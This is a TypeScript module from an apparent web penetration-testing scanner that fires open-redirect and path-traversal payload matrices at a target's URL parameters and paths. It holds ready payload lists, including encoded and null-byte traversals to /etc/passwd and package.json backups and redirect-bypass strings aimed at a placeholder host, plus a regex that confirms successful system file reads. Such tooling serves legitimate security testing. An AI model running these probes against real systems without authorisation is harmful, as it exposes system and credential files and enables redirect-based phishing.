import { writeArtifact, writeJson } from "../core/artifacts.js";
import { request } from "../core/http.js";
import { differential, type Variant } from "../strategies/differential.js";
import { softBaseline } from "../core/baseline.js";

/** Open redirect + path traversal surface: redirect parameter differential
 *  (Location header analysis, scheme/host escape) + traversal encoding
 *  variants against URL/file params (observability = response differential
 *  + error signatures, no outbound callback dependency). */

export interface RtInput {
  readonly baseUrl: string;
  /** candidate parameter names (from param mining); default common redirect params */
  readonly params?: readonly string[];
  /** path-based traversal: append encodings directly to the URL path (…/ftp/file→…/ftp/<payload>) */
  readonly pathTraversal?: boolean;
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
}
export interface RedirectCase {
  readonly url: string;
  readonly param: string;
  readonly payload: string;
  readonly status: number;
  readonly location?: string;
  readonly verdict: "redirects-external" | "redirects-internal" | "no-redirect" | "error";
}
export interface TraversalCase {
  readonly url: string;
  readonly param: string;
  readonly encoding: string;
  readonly payload: string;
  readonly status: number;
  readonly length: number;
  readonly etcdLike: boolean;
}
export interface RtResult {
  readonly redirectProbed: number;
  readonly redirectFindings: RedirectCase[];
  readonly traversalProbed: number;
  readonly traversalFindings: TraversalCase[];
  readonly redirectCases: RedirectCase[];
  readonly traversalCases: TraversalCase[];
  readonly artifacts: { path: string; bytes: number }[];
}

const REDIRECT_PARAMS = ["url", "redirect", "redirect_uri", "redirect_url", "return", "returnUrl", "returnTo", "return_to", "next", "continue", "dest", "destination", "goto", "gotoUrl", "target", "rurl", "forward", "callback", "callbackUrl", "out", "link", "u", "window", "windowName", "data", "reference", "site", "html", "val", "validate", "domain", "callback", "file", "dir", "path"];
const CANARY_HOST = "redirect-probe.example";
/** Content signatures of a successful file read (passwd rows, package manifests, env shebangs). Module rule. */
const FILE_CONTENT = /root:[x*!]?:0:0:|daemon:.*:\/usr\/sbin\/nolist|bin:.*:\/bin\/|www-data:|"dependencies"|"main":|"scripts"|Congratulations[^<]{0,40}(?:egg|challenge)|"#!\/usr\/bin\/env/i;

export const probeRedirectTraversal = async (input: RtInput): Promise<RtResult> => {
  const params = input.params ?? REDIRECT_PARAMS;
  const external = `https://${CANARY_HOST}/x`;
  const redirectPayloads = [
    { name: "absolute", value: external },
    { name: "protocol-relative", value: `//${CANARY_HOST}/x` },
    { name: "scheme-bypass", value: `https:${CANARY_HOST}` },
    { name: "at-sign", value: `https://trusted.example@${CANARY_HOST}/x` },
    { name: "whitespace", value: ` ${external}` },
    { name: "tab-newline", value: `\t\n${external}` },
    { name: "backslash", value: `https:\\\\${CANARY_HOST}` },
    { name: "percent-double-slash", value: `https:%2f%2f${CANARY_HOST}` },
    { name: "subdomain", value: `https://trusted.${CANARY_HOST}` },
    { name: "fragment", value: `https://trusted.example/redirect#${external}` },
  ];
  const traversalEncodings = [
    { name: "plain", value: "../../etc/passwd" },
    { name: "double", value: "....//....//etc/passwd" },
    { name: "url-encoded", value: "%2e%2e%2f%2e%2e%2fetc%2fpasswd" },
    { name: "double-encoded", value: "%252e%252e%252f%252e%252e%252fetc%252fpasswd" },
    { name: "utf8-overlong", value: "%c0%ae%c0%ae%2fetc%2fpasswd" },
    { name: "null-byte", value: "../../etc/passwd%00.png" },
    { name: "semi-null", value: ";../../etc/passwd" },
    { name: "null-suffix-md", value: "package.json%2500.md" },
    { name: "null-suffix-pdf", value: "package.json%2500.pdf" },
    { name: "null-suffix-direct", value: "eastere.gg%2500.md" },
    { name: "dot-bak", value: "package.json.bak" },
    { name: "encoded-dot", value: "package%2Ejson" },
    { name: "double-null", value: "package.json%252500.md" },
  ];
  const opts = { headers: input.headers, proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, identity: { kind: "cookie", value: input.cookie } as const };
  const redirectCases: RedirectCase[] = [];
  const redirectFindings: RedirectCase[] = [];
  const traversalCases: TraversalCase[] = [];
  const traversalFindings: TraversalCase[] = [];
  // Redirect matrix: every param × payload is a variant; the oracle reads the Location header
  // (judge treats every 3xx as a miss, so the oracle runs on any response).
  for (const p of params) {
    const meta = new Map<string, typeof redirectPayloads[number]>();
    const r = await differential({ url: input.baseUrl, method: "GET", headers: input.headers, identity: opts.identity }, redirectPayloads.map((pl): Variant => { meta.set(pl.name, pl); return { name: pl.name, mutate: (spec) => { const u = new URL(spec.url); u.searchParams.set(p, pl.value); return { ...spec, url: u.toString() }; } }; }), {
      outputRoot: input.outputRoot, artifactName: "redirect_cases.json", proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000,
      baseline: { unchanged: false, soft: false }, oracleOnAny: true,
      oracle: ({ response, variant, request }) => {
        const pl = meta.get(variant.name)!;
        const loc = response.headers["location"] ?? response.headers["Location"] ?? "";
        let rc: RedirectCase;
        if (response.status >= 300 && response.status < 400 && loc) {
          let verdict: RedirectCase["verdict"] = "redirects-internal";
          try { const lu = new URL(loc, input.baseUrl); if (lu.hostname === CANARY_HOST) verdict = "redirects-external"; } catch { verdict = "error"; }
          rc = { url: request.url.slice(0, 180), param: p, payload: pl.value, status: response.status, location: loc.slice(0, 180), verdict };
        } else rc = { url: request.url.slice(0, 180), param: p, payload: pl.value, status: response.status, verdict: response.status === 0 ? "error" : "no-redirect" };
        return { hit: rc.verdict === "redirects-external", data: rc };
      },
    });
    for (const c of r.cases) { const rc = c.data as RedirectCase; redirectCases.push(rc); if (rc.verdict === "redirects-external") redirectFindings.push(rc); }
  }
  // soft-404 校准 (core/baseline + core/verdict): a path variant that merely lands on the front-end's
  // fallback page is the server NOT routing the variant.
  // Traversal matrix: param × encoding; the oracle is the file-content regex on an admissible response.
  const soft = await softBaseline(input.baseUrl, { proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000, headers: input.headers, identity: opts.identity });
  const traversalSoftBytes = soft?.bytes ?? null;
  const traversalTargets = (input.params ?? REDIRECT_PARAMS).map((param) => ({ param, make: (v: string) => { const u = new URL(input.baseUrl); u.searchParams.set(param, v); return u.toString(); } }));
  for (const t of traversalTargets) {
    const encMeta = new Map<string, typeof traversalEncodings[number]>();
    const r = await differential({ url: input.baseUrl, method: "GET", headers: input.headers, identity: opts.identity }, traversalEncodings.map((enc): Variant => { encMeta.set(enc.name, enc); return { name: enc.name, mutate: (spec) => ({ ...spec, url: t.make(enc.value) }) }; }), {
      outputRoot: input.outputRoot, artifactName: "traversal_cases.json", proxy: input.proxy, timeoutMs: input.timeoutMs ?? 15000,
      baseline: { unchanged: false, softRef: soft },
      oracle: ({ response, variant, request }) => {
        const enc = encMeta.get(variant.name)!;
        const etcdLike = FILE_CONTENT.test(response.body);
        return { hit: etcdLike, data: { url: request.url.slice(0, 180), param: t.param, encoding: enc.name, payload: enc.value, status: response.status, length: response.bytes, etcdLike } satisfies TraversalCase };
      },
    });
    for (const c of r.cases) { const tc = c.data as TraversalCase | undefined; if (tc) { traversalCases.push(tc); if (tc.etcdLike) traversalFindings.push(tc); } else { const enc = encMeta.get(c.variant)!; traversalCases.push({ url: c.request.slice(0, 180), param: t.param, encoding: enc.name, payload: enc.value, status: c.status, length: c.bytes, etcdLike: false }); } }
  }
  const artifacts = [
    await writeJson(input.outputRoot, "redirect_cases.json", redirectCases),
    await writeJson(input.outputRoot, "traversal_cases.json", { fallbackLength: traversalSoftBytes, probed: traversalCases.length, effective: traversalFindings.length, cases: traversalCases }),
    await writeArtifact(input.outputRoot, "redirect_traversal_findings.md", [
      "# Open redirect / path traversal",
      "",
      "## Open redirects",
      ...redirectFindings.map(f => `- **${f.param}** [${f.payload}] → ${f.status} Location: ${f.location}`),
      "",
      "## Traversal hits",
      ...traversalFindings.map(f => `- **${f.param}** [${f.encoding}] ${f.status} — /etc/passwd 内容特征命中`),
    ].join("\n")),
  ];
  return { redirectProbed: redirectCases.length, redirectFindings, traversalProbed: traversalCases.length, traversalFindings, redirectCases, traversalCases, artifacts };
};
